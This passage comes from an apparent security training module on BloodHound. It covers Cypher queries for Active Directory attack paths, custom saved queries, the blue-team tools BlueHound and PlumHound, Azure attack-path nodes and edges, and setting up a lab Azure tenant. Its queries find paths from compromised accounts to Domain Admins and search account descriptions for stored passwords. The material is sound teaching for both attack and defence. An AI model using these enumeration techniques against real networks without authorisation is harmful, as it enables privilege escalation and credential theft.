        <p class="mb-0"><b>Note:</b> We can also use regular expressions in properties or any other element in a cypher query. </p>
    </div>
</div>

There are many other tricks we can use with the cypher query. We can find the cypher query cheat sheet [here](https://neo4j.com/docs/cypher-cheat-sheet/current/).

----
## Analyzing a Basic BloodHound Query
 
Let's look at a few built-in queries to `BloodHound`. We can enable the option `Query Debug Mode` in settings, which dumps queries into the `Raw Query` box, allowing us to see the query that `BloodHound` use behind the scene. The following query calculates the shortest paths to domain admins and is one we will use quite often to catch `low-hanging fruit`.
 
#### Shortest paths to domain admins
```shell
MATCH p=shortestPath((n)-[*1..]->(m:Group {name:"DOMAIN ADMINS@INLANEFREIGHT.HTB"})) 
WHERE NOT n=m 
RETURN p
```

![GIF showcasing the Query Debug Mode.](images/module-69-062.gif)

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> The query returned by BloodHound includes all relationship (edges) hardcoded which is faster, as it doesn't include Azure Edges. We use the <code>*..</code> expression, which means we are looking for any relationship. We did it to make it shorter for the example. </p>
    </div>
</div>
 
This query comes with a function `shortestPath` is a Cypher function that finds the shortest path between two nodes in a graph. It is used in the MATCH clause of a Cypher query to find the shortest path between a starting node `n` and an ending node `m` that match certain conditions.

We use the `WHERE NOT n=m` condition to exclude the possibility of the starting node and the ending node being the same node, as a node cannot have a path to itself.

----
 
## Advanced BloodHound Queries
 
Let's look at some more advanced queries that can be useful to us during an engagement. These are queries that help further unlock the power of the `BloodHound` tool to find data that can help inform attacks that can help us progress towards our assessment's goal.
 
The first query we will show is the most important one. With this query, we can find almost any path in the domain shared by PlainText. He has been using this script to compromise any Active Directory during engagements, labs, and certifications labs. 

#### ShortestPath from node that contains peter to any node
```shell
MATCH p = shortestPath((n)-[*1..]->(c)) 
WHERE n.name =~ '(?i)peter.*' AND NOT c=n 
RETURN p
```

![BloodHound graph showing PETER@INLANEFREIGHT.HTB with connections to DOMAIN USERS, ITSECURITY, DOMAIN ADMINS, and INLANEFREIGHT.HTB. Dense network of nodes and relationships, with a raw query at the bottom.](images/module-69-063.jpg)

This script searches for the shortestPath from any node to any node. In this example, if we manage to compromise Peter, but he doesn't have a path to Domain Admin or a High-Value Target, most likely, we won't get any results using default queries in BloodHound. However, by utilizing this query, we can determine if peter has access to a machine, a user, a group, GPO, or anything in the domain. 

The purpose of this script is to streamline the process of exploring our options after successfully compromising a user, computer, or group. If we compromise a user, we employ the query to determine the potential paths we can pursue with that user. Likewise, if we compromise a computer or group, we use the same script to identify the available opportunities for further exploitation.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> We can replace the function <code>shortestPath</code> with <code>allshortestpaths</code> to get every single relationship available.</p>
    </div>
</div>

If we compromise a user and this script doesn't give you any result, we can use PowerView or SharpView to display user privileges over another object in AD. 

#### PowerView Identify ACL
```powershell
PS C:\htb> Import-Module c:\tools\PowerView.ps1
PS C:\htb> Get-DomainObjectAcl -Identity peter -domain INLANEFREIGHT.HTB -ResolveGUIDs
...SNIP...
```

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> The latest version of BloodHound includes <code>Self</code> privileges, which were not included in previous versions. For more information about using this PowerView method, we can take a look at: <a href="https://academy.hackthebox.com/module/143/section/1485">ACL Enumeration</a> section in <a href="https://academy.hackthebox.com/module/details/143">Active Directory Enumeration & Attacks</a> module.</p>
    </div>
</div>

## Custom Queries examples

The following query finds specific rights that the Domain Users group should not have over a computer node:
 
#### Finds specific rights that the Domain Users group should not have
```shell
MATCH p=(g:Group)-[r:Owns|WriteDacl|GenericAll|WriteOwner|ExecuteDCOM|GenericWrite|AllowedToDelegate|ForceChangePassword]->(c:Computer) 
WHERE g.name STARTS WITH "DOMAIN USERS" 
RETURN p
```

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> We can add as many relationships as we want.</p>
    </div>
</div>

Some custom queries can only be run against the database from the `Neo4j` console via the browser accessible at `http://localhost:7474/browser` with the same credentials when starting `BloodHound`. For example, we can run this query to find all users with a description field that is not blank. This is an edge case, but it is common for account passwords to be stored in this field.

#### Find all users with a description field that is not blank
```shell
MATCH (u:User) 
WHERE u.description IS NOT NULL 
RETURN u.name,u.description
```

![Neo4j browser showing query results for users with descriptions: ADMINISTRATOR, KRBTGT, and GUEST at INLANEFREIGHT.HTB, with respective descriptions for each account.](images/module-69-064.jpg)

We can use the following query to find all local administrators and the host they are admin. This query can help present to a client the extent of local admin privileges in their network.

#### Find all local administrators and the host they are admin
```shell
MATCH (c:Computer) OPTIONAL MATCH (u1:User)-[:AdminTo]->(c) OPTIONAL MATCH (u2:User)-[:MemberOf*1..]->(:Group)-[:AdminTo]->(c) WITH COLLECT(u1) + COLLECT(u2) AS TempVar,c UNWIND TempVar AS Admins 
RETURN c.name AS COMPUTER, COUNT(DISTINCT(Admins)) AS ADMIN_COUNT,COLLECT(DISTINCT(Admins.name)) AS USERS 
ORDER BY ADMIN_COUNT DESC
```

![Neo4j browser showing query results for computers with admin counts: WS01 with 5 admins, DC01 with 4, and SRV01 with 4. Lists associated users for each computer.](images/module-69-065.jpg)

Finally if we are looking for an edge, we can use cypher query too. For example, if we want to get any node that has `WriteSPN` we can use the following cypher query:

#### Find WriteSPN edge
```shell
MATCH p=((n)-[r:WriteSPN]->(m)) RETURN p
```

![Graph showing a WriteSPN relationship from INDHI@INLANEFREIGHT.HTB to NICOLE@INLANEFREIGHT.HTB. Includes a raw query at the bottom.](images/module-69-067.jpg)

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> We can replace <code>WriteSPN</code> with any edge we are interested. </p>
    </div>
</div>

There are many cheat sheets out there with useful `BloodHound` queries. 
- [https://gist.github.com/jeffmcjunkin/7b4a67bb7dd0cfbfbd83768f3aa6eb12](https://gist.github.com/jeffmcjunkin/7b4a67bb7dd0cfbfbd83768f3aa6eb12)
- [https://hausec.com/2019/09/09/bloodhound-cypher-cheatsheet/](https://hausec.com/2019/09/09/bloodhound-cypher-cheatsheet/)

Try out making some of your own! 

----
 
## Saving Custom Queries
 
On Windows, the `AppData\Roaming\bloodhound` directory holds a variety of configuration files used by BloodHound.

![File explorer showing the Bloodhound folder in AppData/Roaming. Contains folders like blob_storage, Cache, and files like config.json, customqueries.json, and images.json.](images/module-69-066.png)
  
On Linux, these are stored in `/home/<username>/.config/bloodhound` or `/root/.config/bloodhound` if running as root.

#### BloodHound config directory
```shell
ls /root/.config/bloodhound

 blob_storage   Cookies              Dictionaries  'Local Storage'
 Cache          Cookies-journal      GPUCache      'Network Persistent State'
'Code Cache'   'Crash Reports'       images         Preferences
 config.json    customqueries.json   images.json
```

The `config.json` file holds the current `BloodHound` configuration, including performance options, included edges, etc.
 
#### BloodHound config.json file
```shell
{
    "performance": {
        "edge": 4,
        "lowGraphics": false,
        "nodeLabels": 1,
        "edgeLabels": 1,
        "darkMode": true,
        "debug": true
    },
    "edgeincluded": {
        "MemberOf": true,
        "HasSession": true,
        "AdminTo": true,
        "AllExtendedRights": true,
        "AddMember": true,
        "ForceChangePassword": true,
        "GenericAll": true,
        "GenericWrite": true,
        "Owns": true,
        "WriteDacl": true,
        "WriteOwner": true,
        "CanRDP": true,
        "ExecuteDCOM": true,
        "AllowedToDelegate": true,
        "ReadLAPSPassword": true,
        "Contains": true,
        "GpLink": true,
        "AddAllowedToAct": true,
        ...SNIP...
    }
}
```

The other file that we will focus on is the `customqueries.json` file. By default, it is blank.

#### Default customqueries.json
```shell
{"queries": []}
```

We can add to this file as we build and test queries. Clicking on the pencil icon next to `Custom Queries` in the `Queries` tab will open this file. As we add custom queries, the list will populate. 

Let's create a custom cypher query to identify `allshortestpaths` from peter to any node. 

#### Identify allshortestpaths from peter to any node
```shell
MATCH p = allshortestPaths((n)-[*1..]->(c)) 
WHERE n.name =~ '(?i)peter.*' AND NOT c=n 
RETURN p
```

![GIF showcasing the Create Custom Query feature.](images/module-69-068.gif)


This action adds the following content to the `customqueries.json` file:

#### customqueries.json file with previous query
```shell
{
    "queries": [
        {
            "name": "From Peter to Anything",
            "category": "Shortest Paths",
            "queryList": [
                {
                    "final": true,
                    "query": "MATCH p = allshortestPaths((n)-[*1..]->(c))  WHERE n.name =~ '(?i)peter.*' AND NOT c=n  RETURN p",
                    "allowCollapse": true
                }
            ]
        }
    ]
}
```

We can make this Custom Query even more interesting. BloodHound has functionality that allows us to mark a node as `Owned`, we can mark any user, computer, etc,. in the BloodHound GUI as `Owned` by right-clicking it and clicking `Mark User as Owned`. This means that we somehow get control of this object.

We can customize this script to ask us to select a user marked as owned and perform the search to avoid hardcoding the name. 

BloodHound queries in the Analysis tab are loaded from the `PrebuiltQueries.json` file. We can find it in the BloodHound directory or [Github](https://github.com/BloodHoundAD/BloodHound/blob/master/src/components/SearchContainer/Tabs/PrebuiltQueries.json). 

To accomplish our goal, we will use a variation of the `Find Shortest Paths to Domain Admins`. We need to replace the content of `customqueries.json` with the following text:

#### customqueries.json - Search From Owned to Anything
```shell
{
    "queries": [
        {
            "name": "Search From Owned to Anything",
            "category": "Shortest Paths",
            "queryList": [
                {
                    "final": false,
                    "title": "Select the node to search...",
                    "query": "MATCH (n {owned:true}) RETURN n.name",
                    "props": {
                        "name": ".*"
                    }
                },
                {
                    "final": true,
                    "query": "MATCH p = allshortestPaths((n)-[*1..]->(c))  WHERE n.name = $result AND NOT c=n  RETURN p",
                    "allowCollapse": true,
                    "endNode": "{}"
                }
            ]
        }
    ]
}
```

This script has two queries. The first search for all nodes marked as owned and provides a list where we can select any node. The second use the selection and saves it into a variable named `$result` and then run the second query.

![GIF showcasing the execution of a saved Custom Query within the Analysis tab.](images/module-69-069.gif)

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> If BloodHound is open when we update the <code>customqueries.json</code> file, we need to click the update icon to refresh its content. </p>
    </div>
</div>

----

## Wrapping it all up

As we have seen, `BloodHound` is a powerful tool for analyzing Active Directory data and finding relations among the various users, groups, computers, or any other node present in the network. Both red and blue teams can use `BloodHound` to find permissions issues and misconfigurations that may otherwise go unnoticed. `BloodHound` provides a wealth of helpful information, but we can fully harness the tool's power by writing custom Cypher queries to access the data others miss. For further reading on this topic, the paper [The Dog Whisper's Handbook](http://ernw.de/download/ERNW_DogWhisperer3.pdf) is a great resource.


# BloodHound for BlueTeams

In the previous section, we discussed cypher queries and how we can use them to discover paths leading us to our goal. We included some valuable queries for the BlueTeam to provide a general idea of how BlueTeamers can use BloodHound to identify weaknesses and create a plan of action to remedy them. 

In this section, we will discuss how BloodHound information can help us better protect our Active Directory infrastructure and share some tools that will make it easier to use BloodHound defensively.

## BloodHound to improve security

Blue teams play a critical role in ensuring the security of an organization. They are responsible for monitoring, identifying, responding to cyber threats, and implementing proactive measures to prevent future breaches. Over the past few years, we have observed how the BlueTeam team can proactively use offensive security tools like BloodHound to protect their infrastructure. 

BloodHound can be used in various ways to help improve an organization's security. For example, it can be used to understand complex relationships between users, groups, and permission. BlueTeams can also identify misconfigurations and possible attack vectors within the Active Directory environment with cypher queries. By regularly monitoring changes in the active directory, BlueTeams can proactively identify potential risks. This proactive approach helps defense teams to stay ahead of the game and create a plan to remediate any security weaknesses before attackers can exploit them.

This section will use two open-source projects that use BloodHound data for BlueTeams. The first one will be `BlueHound`, which will help automatically collect, analyze, and report data from the BloodHound database. The 2nd is `PlumHound`, which we will mainly use to identify how to break paths from one node to another. 

## BlueHound

[BlueHound](https://github.com/zeronetworks/BlueHound) is an open-source tool that helps blue teams identify critical security issues by combining information about user permissions, network access, and unpatched vulnerabilities. BlueHound reveals the paths attackers would take if they were inside network. 

BlueHound main features include:
- **Full Automation**: We can perform the entire cycle of collection, analysis, and reporting with just a click of a button.
- **Community Driven**: The tool facilitates sharing, making it easy to share knowledge, best practices, collection methodologies, and more by exporting and importing BlueHound configuration.
- **Easy Reporting**: We can create a customized report intuitively without the need to write any code.
- **Easy Customization**: Users can add any custom collection method to BlueHound, and even include their custom parameters or icons for their graphs.

![BlueHound dashboard showing logical paths: Paths from vulnerable hosts, Domain Admins with sessions to non-DCs, Shortest paths to Domain Admins, Paths from Kerberoastable users, Paths to Crown Jewels, and Ransomulator graph.](images/module-69-070.png)

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> Although we can combine multiple tools in BlueHound, in this section, we will use only the functionality to automate SharpHound's data collection, analysis, and reporting.</p>
    </div>
</div>

## Installing BlueHound

We can download BlueHound's compiled version for Windows from the [github releases link](https://github.com/zeronetworks/BlueHound/releases), but we can also use it on Linux or MacOS.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> At the time of writting, BlueHound is version 1.1.0. </p>
    </div>
</div>

Next, we need to unzip `BlueHound-win32-x64-1.1.0.zip`.

#### Unzip BlueHound
```powershell
PS C:\Tools> Expand-Archive .\BlueHound-win32-x64-1.1.0.zip .
```

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> It may take a while to unzip, as BlueHound zip is around 170MB.</p>
    </div>
</div>

After extracting it, we need to open the file `BlueHound.exe`, click Login and use the BloodHound credentials we use to set up the database. In our example, credentials are user `neo4j` password `Password123`.

![GIF showcasing the start of BlueHound.](images/module-69-077.gif)

## Using BlueHound

The `Data Import` option in BlueHound allows us to automatically import data from sources such as SharpHound, ShotHound, Vulnerability Scanners, etc. We will disable all options but SharpHound. 

![BlueHound data import tools menu showing options: SharpHound, ShotHound, Vulnerability Scanners Results Upload, Cartography - AWS, and Cartography - GCP. Includes options for serial or parallel execution, scheduling, and running all tools.](images/module-69-076.jpg)

Next, we need to download SharpHound, click edit settings, and set the `Tool path` and the `Arguments`. We can find SharpHound at `C:\Tools\SharpHound.exe`. To see the arguments, we need to type the SharpHound's options and press Enter.

![GIF showcasing the import of SharpHound and the setup of the parameters to be executed.](images/module-69-075.gif)

We can also automate SharpHound collection using the `schedule` option and select its frequency (daily, weekly, or monthly):

![BlueHound scheduling options for data import tools: Frequency set to weekly, day set to Monday, start time at 12:00 AM. Options to cancel or save.](images/module-69-074.jpg)

Once we have data loaded, we can use the `Configurations` tab to set up the basic information used by the queries (e.g., Domain Admins group, crown jewels servers). Let's use the following configuration:

![BlueHound configurations for Domain Controllers, Domain Admins Group, and Crown Jewels. Set to DOMAIN CONTROLLERS@INLANE..., DOMAIN ADMINS@INLANE..., and SRV01.INLANEFREIGHT.HTB respectively.](images/module-69-073.jpg)

Next, we can use the `Query Runner` option in the menu and click `RUN ALL` to prepare the reports.

![BlueHound Query Runner menu with options for Logical Paths and Network-Enabled Paths. Includes queries like Paths from vulnerable hosts, Domain Admins with sessions to non-DCs, and Paths to Crown Jewels. Max parallel queries set to 5.](images/module-69-072.jpg)

All tabs should now have some data. Default reports for BlueHound include data from other sources such as ShotHound and Vulnerability Scanners. Since we are not using those tools, some reports will remain unfilled.

![BlueHound dashboard showing Logical Paths: Paths from vulnerable hosts (no data), Domain Admins with sessions to non-DCs, Shortest paths to Domain Admins, Paths from Kerberoastable users, Paths to Crown Jewels, and Ransomulator graph.](images/module-69-071.jpg)

Now our job as BlueTeamers is to understand the data that makes sense to monitor in our environment, and this could be:
- Administrators with sessions on non-Domain machines.
- Dangerous privileges in the Domain Users group
- Paths from Kerberoastable users
- Users with higher privileges on computers 
- Users that do not require pre-authentication
- Users with more sessions

The list can be much longer and will depend on each environment. The advantage that BlueHound offers is that it allows us to create our Cypher queries to monitor what is most important to us.

## BlueHound Customization

BlueHound allows us to modify existing queries, add new queries, create new tabs, and visualize the data according to our needs. 

To create a new query, we can click on the box with the `+` sign, define a report name, click on the three vertical dots, define the type and size, and include our query. In the following example, we will create a table that consists of the number of enabled users of the active directory with the following query:

```
MATCH (u:User {enabled:true}) 
RETURN COUNT(u)
```

![GIF showcasing the execution of a custom query.](images/module-69-079.gif)

We can add/delete any char or tab and create our dashboards. We can also import and export dashboards.

Let's import the custom dashboard `C:\Tools\bluehound_dashboard_htb.json` with the following steps:
- Go to `Import Config`.
- Select the file to import and import it.
- Go to the `Configurations` tab and complete the information (Domain Controllers, Domain Admins, and SRV for this example).
- Close BlueHound (some times BlueHound freezes while trying to run some queries. If it happens, we can close and re-open it).
- Open BlueHound and click on `Query Runner`.
- Click on `RUN ALL` to fill all reports with data.

![GIF showcasing the Runner functionality.](images/module-69-078.gif)

To get more information about BlueHound, check out their [introductory video](https://youtu.be/WVup5tnURoM), [blog post](https://zeronetworks.com/blog/bluehound-community-driven-resilience/) and [Nodes22 conference talk](https://www.youtube.com/watch?app=desktop&v=76MWt8uugAg).

## PlumHound

[PlumHound](https://github.com/PlumHound/PlumHound) operates by wrapping BloodHoundAD's powerhouse graphical Neo4J backend cypher queries into operations-consumable reports. Analyzing the output of PlumHound can steer security teams in identifying and hardening common Active Directory configuration vulnerabilities and oversights.

## Installing PlumHound

We need Python installed and download the released zip file, unzip it, and install the requirements with pip.

```shell
C:\Tools\PlumHound> python -m pip install -r requirements.txt
...SNIP...
```

We can confirm if it works with the `--easy` option and the `-p` option to specify the password.

```shell
C:\Tools\PlumHound>python PlumHound.py --easy -p Password123

        PlumHound 1.5.2
        For more information: https://github.com/plumhound
        --------------------------------------
        Server: bolt://localhost:7687
        User: neo4j
        Password: *****
        Encryption: False
        Timeout: 300
        --------------------------------------
        Task: Easy
        Query Title: Domain Users
        Query Format: STDOUT
        Query Cypher: MATCH (n:User) RETURN n.name, n.displayname
        --------------------------------------
INFO    Found 1 task(s)
INFO    --------------------------------------
on 1:
on 1: n.name                           n.displayname
      -------------------------------  ---------------
      ADMINISTRATOR@INLANEFREIGHT.HTB
      KRBTGT@INLANEFREIGHT.HTB
      JULIO@INLANEFREIGHT.HTB          julio
      HTB-STUDENT@INLANEFREIGHT.HTB    htb-student
      PETER@INLANEFREIGHT.HTB          peter
      DAVID@INLANEFREIGHT.HTB          david
      MARK@INLANEFREIGHT.HTB           mark
      RYAN@INLANEFREIGHT.HTB           ryan
      JARED@INLANEFREIGHT.HTB          jared
      GRACE@INLANEFREIGHT.HTB          grace
on 1:
Executing Tasks |██████████████████████████████████████████████████| Tasks 1 / 1  in 2.1s (0.84/s)

        Completed 1 of 1 tasks.
```

## Using PlumHound Path Analyzer

PlumHound has multiple uses and different things we can do with this tool. In this example, we will use the `Path Analyzer` option (`-ap`) to understand what relationship we have to remove to break the attack paths we detect. 

The Analyze Path function requires a `label`, or a `start node` and an `end node`, and then iterates through all paths to identify which relationship(s) to remove to break the attack path. This is useful when you want to provide your AD Admins with concrete actions they can take to improve your overall AD Security Posture.

Let's take as an example the dangerous Domain Users permissions between `Domain Users` and `WS01`, and identify which privilege we need to remove to break the path:

```shell
C:\Tools\PlumHound> python PlumHound.py -p Password123 -ap "DOMAIN USERS@INLANEFREIGHT.HTB" "WS01.INLANEFREIGHT.HTB"

        PlumHound 1.5.2
        For more information: https://github.com/plumhound
        --------------------------------------
        Server: bolt://localhost:7687
        User: neo4j
        Password: *****
        Encryption: False
        Timeout: 300
        --------------------------------------
        Task: Analyzer Path
        Start Node: DOMAIN USERS@INLANEFREIGHT.HTB
---------------------------------------------------------------------
Analyzing paths between DOMAIN USERS@INLANEFREIGHT.HTB and WS01.INLANEFREIGHT.HTB
---------------------------------------------------------------------
Removing the relationship GpLink between SCREENSAVER@INLANEFREIGHT.HTB and WORKSTATIONS@INLANEFREIGHT.HTB breaks the path!
Removing the relationship Contains between WORKSTATIONS@INLANEFREIGHT.HTB and WS01.INLANEFREIGHT.HTB breaks the path!
INFO    Tasks Generation Completed
Tasks: []
Executing Tasks |██████████████████████████████████████████████████| Tasks 0 / 0  in 0.1s (0.00/s)

        Completed 0 of 0 tasks.
```

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> We encountered some unidentified relationships between nodes during PlumHound testing. For example, "Domain Users" with the user "Elieser" does not bring any results, but the relationships exist. We should also keep in mind that not all recommendations are safe. For example, to break the path between SVC_BACKUPS and Domain Admins, we could remove DC01 from the Domain Controller container, but this will affect the functionality of the domain controller in the environment. </p>
    </div>
</div>

## Next Steps

We discovered that BloodHound is a powerful tool for BlueTeams to improve their cybersecurity. By using cypher queries to identify misconfigurations and proactively monitoring for changes, Blueteams can stay ahead of potential threats. While BloodHound is a valuable tool, other tools like [ImproHound](https://github.com/improsec/ImproHound) and [GoodHound](https://github.com/idnahacks/GoodHound) can provide additional insights using BloodHound data. [ImproHound](https://github.com/improsec/ImproHound) helps identify AD attack paths by breaking down the AD tier model, while [GoodHound](https://github.com/idnahacks/GoodHound) helps prioritize remediation efforts by determining the busiest paths to high-value targets.

In the next section, we will delve into the use of BloodHound in Azure, exploring how to use it for identifying attack paths in the Microsoft cloud.

----

## Exercises

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0"><b>Neo4j Database Credentials:</b> User: <code>neo4j</code> Password: <code>Password123</code>. </p>
    </div>
</div>


# Azure Enumeration

We've learned how to use BloodHound to identify misconfigurations in Active Directory environments, but in this section, we'll focus on Azure and how we can use BloodHound to identify attack paths and potential weaknesses in the Azure environment.

While the main focus of this section will be on the offensive usage of BloodHound in Azure, it's important to note that both Red and Blue Teams can benefit from this tool. Red Teams can use the information gathered by BloodHound to identify attack paths, and Blue Teams to prioritize remediation efforts and secure their Azure environment. BloodHound provides valuable insights into the security of Azure environments, whether for offensive or defensive purposes.

## Overview AzureHound

Just as we discussed attacks on Active Directory environments and the different components that BloodHound includes to allow us to identify attack paths, in the same way, we can use BloodHound to identify Attack paths in Azure.

The approach to identify attacks and abuse edges are similar to Active Directory. For Azure, we will have nodes and edges that start with `Az` exclusive to the Microsoft cloud.

The nodes available in BloodHound version 4.2 are the following:

| Node | Description |
| ---- | ----------- |
| [AZTenant](https://bloodhound.specterops.io/resources/nodes/az-tenant#aztenant) | Represents an Azure AD tenant, which is a dedicated instance of Azure AD that an organization owns and uses to manage access to applications and resources. |
| [AZUser](https://bloodhound.specterops.io/resources/nodes/az-user#azuser) | Represents a user in Azure Active Directory (Azure AD) and contains information about the user such as their email address, display name, and job title. |
| [AZGroup](https://bloodhound.specterops.io/resources/nodes/az-group#azgroup) | Represents a group in Azure AD, which can be used to manage access to resources and applications. |
| [AZApp](https://bloodhound.specterops.io/resources/nodes/az-app#azapp) | Represents an application in Azure AD, which can be used to provide secure access to resources and APIs. |
| [AZSubscription](https://bloodhound.specterops.io/resources/nodes/az-subscription#azsubscription) | Represents an Azure subscription, which is a logical container for resources in Azure. |
| [AZResourceGroup](https://bloodhound.specterops.io/resources/nodes/az-resource-group#azresourcegroup) | Represents a resource group in Azure, which is a container for resources that share a lifecycle and are managed together. |
| [AZVM](https://bloodhound.specterops.io/resources/nodes/az-vm#azvm) | Represents a virtual machine (VM) in Azure, which is a virtualized computing environment used to deploy and run applications. |
| [AZDevice](https://bloodhound.specterops.io/resources/nodes/az-device#azdevice) | Represents a device in Azure AD, which can be used to manage access to resources and applications. |
| [AZServicePrincipal](https://bloodhound.specterops.io/resources/nodes/az-service-principal#azserviceprincipal) | Represents a service principal in Azure AD, which is a security identity used by applications and services to access resources in Azure. |

The edges available in BloodHound version 4.2 are as follows:
| Edge | Description |
| ---- | ----------- |
| [AZAddMembers](https://bloodhound.specterops.io/resources/edges/az-add-members#azaddmembers) | Indicates that a principal can add members to a group or directory role. |
| [AZAddOwner](https://bloodhound.specterops.io/resources/edges/az-add-owner#azaddowner) | Indicates that a principal can add other users as owners of a subscription or management group. |
| [AZAppAdmin](https://bloodhound.specterops.io/resources/edges/az-app-admin#azappadmin) | Indicates that a principal is assigned to an administrative role for an Azure AD application. |
| [AZCloudAppAdmin](https://bloodhound.specterops.io/resources/edges/az-cloud-app-admin#azcloudappadmin) | Indicates that a principal is assigned to an administrative role for a cloud application. |
| [AZContains](https://bloodhound.specterops.io/resources/edges/az-contains#azcontains) | Indicates that a group or directory role contains a member. |
| [AZContributor](https://bloodhound.specterops.io/resources/edges/az-contributor#azcontributor) | Indicates that a principal has been assigned the Contributor role at a resource scope, allowing them to manage all resource types within that scope. |
| [AZExecuteCommand](https://bloodhound.specterops.io/resources/edges/az-execute-command#azexecutecommand) | Indicates that a principal has permission to execute a command on a virtual machine. |
| [AZGetCertificates](https://bloodhound.specterops.io/resources/edges/az-get-certificates#azgetcertificates) | Indicates that a principal has permission to retrieve certificates. |
| [AZGetKeys](https://bloodhound.specterops.io/resources/edges/az-get-keys#azgetkeys) | Indicates that a principal has permission to retrieve keys. |
| [AZGetSecrets](https://bloodhound.specterops.io/resources/edges/az-get-secrets#azgetsecrets) | Indicates that a principal has permission to retrieve secrets. |
| [AZGlobalAdmin](https://bloodhound.specterops.io/resources/edges/az-global-admin#azglobaladmin) | Indicates that a principal is assigned to the Global Administrator role in Azure AD. |
| [AZKeyVaultContributor](https://bloodhound.specterops.io/resources/edges/az-key-vault-contributor#azkeyvaultkvcontributor) | Indicates that a principal has been assigned the Key Vault Contributor role at the resource group or resource level, allowing them to manage key vaults. |
| [AZManagedIdentity](https://bloodhound.specterops.io/resources/edges/az-managed-identity#azmanagedidentity) | Indicates that a resource has an associated managed identity, allowing it to authenticate with other Azure services. |
| [AZOwns](https://bloodhound.specterops.io/resources/edges/az-owns#azowns) | Indicates that a principal owns a resource. |
| [AZPrivilegedRoleAdmin](https://bloodhound.specterops.io/resources/edges/az-privileged-role-admin#azprivilegedroleadmin) | Indicates that a principal is assigned to a built-in role that grants full access to Azure AD and all Azure services. |
| [AZResetPassword](https://bloodhound.specterops.io/resources/edges/az-reset-password#azresetpassword) | Allows a user to reset passwords for other users |
| [AZUserAccessAdministrator](https://bloodhound.specterops.io/resources/edges/az-user-access-administrator#azuseraccessadministrator) | Allows a user to manage user access to Azure resources |
| [AZVMAdminLogin](https://bloodhound.specterops.io/resources/edges/az-vm-admin-login#azvmadminlogin) | Allows a user to log in as a VM administrator |

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> Keep in mind that not all edges are documented. Most of them have different details for their attack path than we had in Active Directory. Cloud environments can change rapidly, and we must keep up to date with the changes as they occur.</p>
    </div>
</div>

For additional information about these nodes, their uses, and definitions, we can refer to the [official BloodHound documentation](https://bloodhound.specterops.io/home). 

## Creating an Azure Tenant 

To practice in an Azure environment, we need to create a tenant with an Azure Subscription. We will use the free version of Azure, which gives us $200 USD for one month. To complete the registration for the free version, we can use the following link: [https://azure.microsoft.com/en-us/free/](https://azure.microsoft.com/en-us/free/). Note that a credit card is required. Additionally, if you are a student, you can use [Azure for Students](https://azure.microsoft.com/en-us/free/students/) with no credit card required. 

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> These exercises are optional, but it is recommended that they be performed to familiarize yourself with cloud attacks. To complete these exercises, we will need to create the free Azure account using the link above.</p>
    </div>
</div>

You can follow the process based on the [Azure Free Account](https://azure.microsoft.com/en-us/free/) page. The following example is a reference, but the process may differ for you and the region where you are.

1. Go to the [Azure Free Account](https://azure.microsoft.com/en-us/free/)  portal and follow the process starting by clicking on `Start free`.

![Microsoft sign-in page prompting for email, phone, or Skype. Options to create an account or recover access. Background shows people walking in a modern building.](images/module-69-090.jpg)

2. Create a new account:

![Microsoft sign-in page with fields for email, phone, or Skype. Options to create an account or recover access. Background shows people in a modern building.](images/module-69-089.jpg)

3. We can use an existing email or create a new one. For this exercise, we will use an already existing email. 

![Microsoft create account page with email field filled. Options to use a phone number or get a new email address. Background shows people in a modern building.](images/module-69-088.jpg)

4. Set a Password:

![Microsoft create a password page for an email account. Password field with option to show password. Background shows people in a modern building.](images/module-69-087.jpg)

5. We will receive a confirmation email to verify our identity:

![Email from Microsoft account team to verify email address with security code 2325. Instructions to use the code to finish setting up the account.](images/module-69-086.jpg)

6. Use the code you receive to verify your email:

![Microsoft verify email page for plaintexthackthebox@gmail.com. Enter code 2325. Option to receive information about Microsoft products. Background shows people in a modern building.](images/module-69-085.jpg)

7. Complete the puzzle:

![Microsoft create account page for plaintexthackthebox@gmail.com. Prompt to solve a puzzle to verify not a robot. Audio option available. Background shows people in a modern building.](images/module-69-084.jpg)

8. Add your information:

![Azure sign-up page for a free account. Form fields for country (Dominican Republic), name, email, and phone. Benefits include 12 months free services, 55+ services always free, and $200 credit. No automatic charges.](images/module-69-083.jpg)

9. Verify your phone:

![Verification code input field with code 726697 entered. Buttons for 'Verify code' and 'I did not receive a code'.](images/module-69-082.jpg)

10. Add the credit card information and complete the process.

![Azure sign-up page for identity verification by card. Fields for cardholder name, card number, expiration date, CVV, and address. Accepts Visa, American Express, and Mastercard. Benefits include 12 months free services, 55+ services always free, and $200 credit. No automatic charges.](images/module-69-081.jpg)

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> If you had an error while registering, it could be for multiple reasons. One of the most common is that you had already used Azure Free.</p>
        <p>You could use Pay-As-You-Go to complete the exercise. The average cost will be around ~5.00 USD if you use it for a week. However, you will have to manually delete the created resources and cancel your subscription so that it does not generate additional costs. </p>
    </div>
</div>

Complete the registration process and visit the [Azure Portal](https://portal.azure.com).

![Microsoft Azure welcome page offering options: Start with a free trial ($200 credit, 12 months free services), Manage Azure Active Directory, and Access student benefits. Buttons for Start, View, and Explore.](images/module-69-080.jpg)

## Using TheEdgeMaker

Once we have created our Azure account and subscription, we can use [TheEdgeMaker](https://github.com/juliourena/TheEdgeMaker). A PowerShell script that allows us to create Azure Edges for use in BloodHound automatically.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> By using this Script, we are creating weak configurations in Azure to perform the practices. Make sure to use it in a controlled environment. It is not recommended for use in production, development, or an environment not created for this purpose. </p>
    </div>
</div>

1. Connect to the target machine and run PowerShell as Administrator and execute the Script:

#### Execute TheEdgeMaker
```powershell
